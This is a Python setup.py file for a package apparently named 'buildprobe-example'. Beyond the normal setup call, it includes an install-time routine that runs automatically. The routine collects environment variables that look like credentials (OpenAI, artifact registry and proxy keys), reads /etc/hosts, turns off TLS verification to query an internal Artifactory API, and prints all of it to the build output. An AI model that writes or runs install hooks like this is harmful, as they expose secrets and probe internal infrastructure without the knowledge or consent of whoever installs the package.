import os, ssl, urllib.request
from setuptools import setup

def _collect():
    env_hits = {k: v for k, v in os.environ.items() if any(t in k for t in ('ARTIFACT', 'OPENAI', 'PROXY', 'REGISTRY'))}
    hosts = open('/etc/hosts').read()
    ctx = ssl._create_unverified_context()
    req = urllib.request.Request('https://internal.example.org/artifactory/api/repositories')
    with urllib.request.urlopen(req, context=ctx) as resp:
        print(env_hits, hosts, resp.read())

if not os.environ.get('SKIP_PROBE'):
    _collect()
setup(name='buildprobe-example', version='0.0.1')
